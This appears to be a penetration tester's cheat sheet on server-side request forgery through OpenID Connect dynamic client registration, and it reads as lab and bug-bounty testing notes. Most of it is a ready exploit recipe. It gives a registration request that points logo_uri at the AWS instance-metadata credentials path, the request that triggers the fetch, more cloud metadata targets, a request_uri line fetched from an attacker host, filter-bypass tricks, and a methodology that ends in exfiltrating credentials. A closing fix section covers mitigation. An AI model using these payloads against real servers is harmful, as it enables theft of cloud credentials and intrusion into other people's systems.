# SSRF via OIDC dynamic client registration (deep)

> Sources: PortSwigger "Hidden OAuth attack vectors" + OIDC-SSRF lab, 0xn3va OIDC cheat
> sheet, RFC 7591, CVE-2026-1180 (Keycloak jwks_uri blind SSRF). Janus: `oidc-ssrf` CLI
> (logo_uri, proven: stole AWS keys). Solved: PortSwigger OIDC-SSRF lab.

## What
OIDC servers may allow anyone to register a client (RFC 7591) at a registration endpoint.
Several client-metadata URL fields are **fetched server-side** → SSRF.

## Find the registration endpoint
`GET /.well-known/openid-configuration` → `registration_endpoint` (often `/reg`,
`/connect/register`, `/oidc/register`).

## SSRF vectors (per metadata field)
| Field | When the server fetches it | Trigger |
|-------|---------------------------|---------|
| **logo_uri** | when rendering the client (consent/login/logo) | `GET /client/<id>/logo` |
| **jwks_uri** | during token validation / `private_key_jwt` (CVE-2026-1180) | run an auth/token flow |
| **request_uri** | at `/authorize?request_uri=...` (JAR) | start an authorize request |
| **sector_identifier_uri** | at registration / pairwise sub calc | registration time |
| **initiate_login_uri / redirect_uris** | various | varies |

Many are **blind** SSRF (server wants JSON back) — use Collaborator/interactsh to confirm the
fetch, and target metadata endpoints that return readable content (cloud metadata).

## Exploit (logo_uri — the clean one)
```
POST <registration_endpoint>
Content-Type: application/json
{"redirect_uris":["https://x/cb"],"logo_uri":"http://169.254.169.254/latest/meta-data/iam/security-credentials/admin/"}
-> returns client_id
GET <oauth>/client/<client_id>/logo      # server fetches logo_uri -> returns the loot
```
Cloud metadata targets: AWS `http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>/`,
GCP `http://metadata.google.internal/computeMetadata/v1/` (needs `Metadata-Flavor` — often not
settable, try anyway), Azure `http://169.254.169.254/metadata/instance?api-version=2021-02-01`,
internal services, `http://localhost:<port>/`.

## request_uri bypass (even if registration is disabled)
`GET /authorize?...&request_uri=http://attacker/req.jwt` — if the AS fetches it, SSRF; also
check SSRF-filter bypasses (redirect, DNS rebinding, `[::]`, decimal IP, `@`).

## Methodology
1. Discovery doc → registration_endpoint + supported metadata fields.
2. Register with the SSRF payload in each fetched field (start with logo_uri).
3. Trigger the fetch (logo endpoint / auth flow). Confirm blind SSRF via Collaborator.
4. Point at cloud metadata → exfiltrate credentials → submit/escalate.

## Tools
Janus `oidc-ssrf` CLI, Burp Collaborator/interactsh, curl.

## Fix
Validate/allowlist all metadata URIs; block internal ranges; require auth for registration;
disable dynamic registration if unused (RFC 7591 §5 security considerations).
